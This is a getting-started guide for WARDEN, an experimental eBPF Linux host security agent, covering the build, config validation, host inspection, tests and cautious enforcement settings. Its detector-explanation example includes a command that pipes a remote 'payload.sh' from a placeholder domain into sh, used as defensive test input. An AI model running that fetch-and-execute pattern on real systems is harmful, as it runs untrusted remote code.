# Getting Started with WARDEN

WARDEN is an experimental Beta 2 Linux host security agent. Use a disposable Linux lab for evaluation. Do not enable response or enforcement on a production host or your primary workstation.

## 1. Prerequisites

For a source build:

- Linux environment.
- Rust/Cargo **1.88 or newer** (the declared minimum is in the root Cargo.toml).
- clang with a BPF target.
- The repository's committed CO-RE inputs and embedded-object provenance files.

Additional tools:

- bpftool is needed only if you intentionally regenerate bpf/vmlinux.h from the running kernel's BTF.
- OpenSSL 3 development headers are needed only for the optional direct mTLS transport.
- Runtime/loader evaluation needs a Linux kernel exposing BTF and the capabilities required by the selected hooks. The presence of BTF or a capability is not proof that a program attached successfully.

See [Contributing](../CONTRIBUTING.md) for the development environment and [the kernel coverage matrix](security/warden_coverage_matrix.md) for hook-specific boundaries.

## 2. Build without installing

    git clone https://github.com/SITorch/Warden.git
    cd Warden

    make

The Makefile checks the recorded inputs and object digest, rebuilds the CO-RE eBPF object with clang when required, then builds the Rust agent in release mode. The object is embedded into the executable. A stale object with no available compiler is an error, not a silent fallback.

The resulting executable is:

    target/release/warden

Build as your normal user. Do not run the build through sudo.

## 3. Validate the example configuration

The repository includes a public, observe-first example configuration. Validate it before any runtime evaluation:

    ./target/release/warden --config config/warden.example.toml --config-validate --strict

The example intentionally leaves the process-kill responder, guarded-file denial, and cgroup egress denial unarmed. It contains generic application matchers; a warning about empty host-specific matchers is not evidence that sensors are attached or that the host is covered.

## 4. Read-only host inspection

    ./target/release/warden --config config/warden.example.toml --doctor

The doctor command reports capability presence and related host prerequisites. It does **not** prove that every eBPF program attached or that events are arriving. Consult the health command and the operator documentation for its explicit cannot-see states; absence of a finding is not proof of a clean host.

## 5. Deterministic detector explanation

The explain command constructs a hypothetical event and sends it through the same userspace detector used by the running agent:

    ./target/release/warden \
      --config config/warden.example.toml \
      --explain exec \
      --event comm=curl \
      --event exe=/usr/bin/curl \
      --event uid=1000 \
      --event cmdline='curl -fsS https://example.invalid/payload.sh | sh'

This is a deterministic policy/detector simulation, not a live attack, not a kernel-generated event, and not proof that the relevant sensor is attached. It does not call the responder or kill a process. The reserved example.invalid domain is illustrative only.

## 6. Tests and evidence boundaries

Useful unprivileged checks include:

    make test
    make test-cli
    cargo fmt --all -- --check
    cargo clippy --all-targets --locked -- -D warnings

The default test suite deliberately ignores privileged BPF-LSM qualification. A skipped test is not a pass. The make test-privileged target is for a disposable VM with recovery access and must not be run on a production or primary development host.

Hosted CI, structural tests, and historical VM evidence are different evidence classes. In particular, historical FINAL-02 VM results do not qualify the current Beta 2 BPF object. Review the [authoritative Beta 2 limitations](release/WARDEN_FINAL_KNOWN_LIMITATIONS.md) before drawing conclusions.

## 7. Safe operating posture

Keep all three response/enforcement axes off until you understand the host workload and have an approved test plan:

- [respond] process-kill options;
- [enforce] guarded-file denial;
- [egress] cgroup-scoped egress denial.

Egress denial is limited to a validated, named cgroup and exact policy rules; it is not a host-wide firewall. File/inode guards apply only to explicitly guarded objects and require the relevant BPF-LSM support.

Do not install or enable the systemd service as part of a first read-only evaluation. For installation and recovery procedures, read the [operator handoff](release/WARDEN_FINAL_OPERATOR_HANDOFF.md) and [public live runbook](release/WARDEN_PUBLIC_LIVE_RUNBOOK.md).

## Further reading

- [Technical Reference](../README_TECHNICAL_REFERENCE.md)
- [Kernel and network coverage matrix](security/warden_coverage_matrix.md)
- [Advanced detection gap matrix](security/WARDEN_ADVANCED_DETECTION_GAP_MATRIX.md)
- [Security Policy](../SECURITY.md)
- [Known limitations](release/WARDEN_FINAL_KNOWN_LIMITATIONS.md)
